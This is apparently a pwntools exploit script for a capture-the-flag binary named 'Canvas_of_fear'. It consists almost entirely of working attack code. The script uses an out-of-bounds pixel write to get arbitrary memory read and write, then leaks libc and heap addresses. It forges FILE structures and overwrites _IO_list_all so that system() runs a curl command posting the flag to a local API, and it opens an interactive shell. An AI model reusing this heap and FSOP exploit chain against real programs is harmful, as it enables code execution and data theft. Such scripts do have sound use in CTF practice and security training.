from pwn import *
import struct
import time
import requests
import json

context.log_level = 'info'
context.arch = 'amd64'

libc = ELF('/home/kali/CTF/midnightctf2026/pwn/Canvas_of_fear/libc.so.6')
MAIN_ARENA_OFFSET = libc.sym.main_arena + 96

# Offsets from pixA (hardcoded from heap layout analysis)
OFF_B_WIDTH = 0x24
OFF_B_PTR   = 0x30
OFF_C_PIX   = 0x80

LOCAL = True
REMOTE_URL = "http://dyn-03.midnightflag.fr:12317"

if LOCAL:
    p = process('./canvas_manager_debug', cwd='/home/kali/CTF/midnightctf2026/pwn/Canvas_of_fear')
    p.recvline()

def create(cid, w, h):
    p.sendline(f'CREATE {cid} {w} {h}'.encode())
    return p.recvline().strip()

def set_pixel(cid, x, y, color):
    cmd = f'SET {cid} {x} {y} 0x{color:06X}'
    assert '-' not in cmd
    p.sendline(cmd.encode())
    return p.recvline().strip()

def get_canvas(cid):
    p.sendline(f'GET {cid}'.encode())
    line1 = p.recvline().strip()
    if line1.startswith(b'GET'):
        line2 = p.recvline().strip()
        return [int(px.strip(), 16) for px in line2.decode().strip('()').split(',')]
    return None

def delete_canvas(cid):
    p.sendline(f'DELETE {cid}'.encode())
    return p.recvline().strip()

def calc_xy(w, idx):
    unsigned = idx & 0xFFFFFFFF
    for x in range(w):
        rem = (unsigned - x) & 0xFFFFFFFF
        if rem % w == 0:
            y = rem // w
            if y <= 0x7FFFFFFF: return x, y
    return None, None

def pixels_to_bytes(px):
    return b''.join(bytes([(p>>16)&0xff,(p>>8)&0xff,p&0xff]) for p in px)

def w3(off, b3):
    assert off % 3 == 0
    x, y = calc_xy(2, off // 3)
    set_pixel(1, x, y, (b3[0]<<16)|(b3[1]<<8)|b3[2])

def wptr_via_A(off, addr):
    b = struct.pack('<Q', addr)
    w3(off, b[0:3]); w3(off+3, b[3:6]); w3(off+6, bytes([b[6], b[7], 0]))

def write_at(addr, data):
    wptr_via_A(OFF_B_PTR, addr)
    for i in range(0, len(data), 3):
        chunk = data[i:i+3]
        if len(chunk) < 3:
            chunk = chunk + b'\x00' * (3 - len(chunk))
        pixel_idx = i // 3
        x = pixel_idx % 256
        y = pixel_idx // 256
        color = (chunk[0]<<16)|(chunk[1]<<8)|chunk[2]
        set_pixel(2, x, y, color)

# ===== EXPLOIT =====
log.info("Creating canvases...")
create(1, 2, 2)
create(2, 2, 2)
create(3, 50, 10)
create(4, 2, 2)

log.info("Inflating A.height and B.width...")
x, y = calc_xy(2, -8)
set_pixel(1, x, y, 0x001000)  # A.height = 4096
w3(OFF_B_WIDTH, bytes([0x00, 0x01, 0x00]))  # B.width = 256

log.info("Freeing canvas C for libc leak...")
delete_canvas(3)

pixels = get_canvas(1)
raw = pixels_to_bytes(pixels)

# Leak libc from unsorted bin fd
fd = struct.unpack_from('<Q', raw, OFF_C_PIX)[0]
libc_base = fd - MAIN_ARENA_OFFSET
log.success(f"libc base: {libc_base:#x}")

# Leak heap from structB pixel_data_ptr (at pixA + 0x30)
pixB_addr = struct.unpack_from('<Q', raw, OFF_B_PTR)[0]
pixA_addr = pixB_addr - 0x40
pixC_addr = pixA_addr + OFF_C_PIX
log.success(f"heap: pixA={pixA_addr:#x} pixC={pixC_addr:#x}")

# Compute addresses
io_list_all    = libc_base + libc.sym._IO_list_all
io_wfile_jumps = libc_base + libc.sym._IO_wfile_jumps
system_addr    = libc_base + libc.sym.system

fake_file_addr       = pixC_addr + 0x10
fake_wide_data_addr  = fake_file_addr + 0x100
fake_wide_vtable_addr = fake_file_addr + 0x200
lock_addr            = fake_file_addr + 0x300

log.info(f"fake FILE @ {fake_file_addr:#x}")

# Build the system command for exfiltration
exfil_cmd = b" curl -HContent-Type:application/json -d'{\"content\":\"'$(/app/read_flag)'\"}' 127.0.0.1:5080/api/message"
if LOCAL:
    # For local testing, just run sh
    exfil_cmd = b" cat flag.txt"

assert len(exfil_cmd) <= 104, f"Command too long: {len(exfil_cmd)}"
log.info(f"Command ({len(exfil_cmd)} bytes): {exfil_cmd}")

# Build fake FILE struct
fake_file = bytearray(0xe0)

# Place command at the start
fake_file[0:len(exfil_cmd)] = exfil_cmd
# Null terminator (if command doesn't fill to 0x68, zeros already there)
# Fields after the command string that need specific values:

# _chain at 0x68: NULL (end of list) — bytes after command are already 0
# _lock at 0x88: valid writable address
struct.pack_into('<Q', fake_file, 0x88, lock_addr)
# _wide_data at 0xa0
struct.pack_into('<Q', fake_file, 0xa0, fake_wide_data_addr)
# _mode at 0xc0: > 0 for wide mode
struct.pack_into('<i', fake_file, 0xc0, 1)
# vtable at 0xd8: _IO_wfile_jumps
struct.pack_into('<Q', fake_file, 0xd8, io_wfile_jumps)

# Build fake wide_data
fake_wide_data = bytearray(0xf0)
struct.pack_into('<Q', fake_wide_data, 0x18, 0)  # write_base = 0
struct.pack_into('<Q', fake_wide_data, 0x20, 1)  # write_ptr = 1
struct.pack_into('<Q', fake_wide_data, 0x30, 0)  # buf_base = 0
struct.pack_into('<Q', fake_wide_data, 0xe0, fake_wide_vtable_addr)

# Build fake wide_vtable
fake_wide_vtable = bytearray(0x70)
struct.pack_into('<Q', fake_wide_vtable, 0x68, system_addr)

log.info("Writing FSOP payload to heap...")
write_at(fake_file_addr, bytes(fake_file))
write_at(fake_wide_data_addr, bytes(fake_wide_data))
write_at(fake_wide_vtable_addr, bytes(fake_wide_vtable))
write_at(lock_addr, b'\x00' * 16)

log.info("Overwriting _IO_list_all...")
write_at(io_list_all, struct.pack('<Q', fake_file_addr))

log.success("Triggering EXIT...")
p.sendline(b'EXIT')

time.sleep(1)

try:
    out = p.recv(timeout=2)
    log.success(f"Output: {out}")
except:
    pass

if LOCAL:
    p.sendline(b'echo PWNED; id; cat flag.txt')
    time.sleep(0.5)
    try:
        out = p.recv(timeout=2)
        log.success(f"Shell:\n{out.decode()}")
    except:
        log.error("No shell")
    p.interactive()
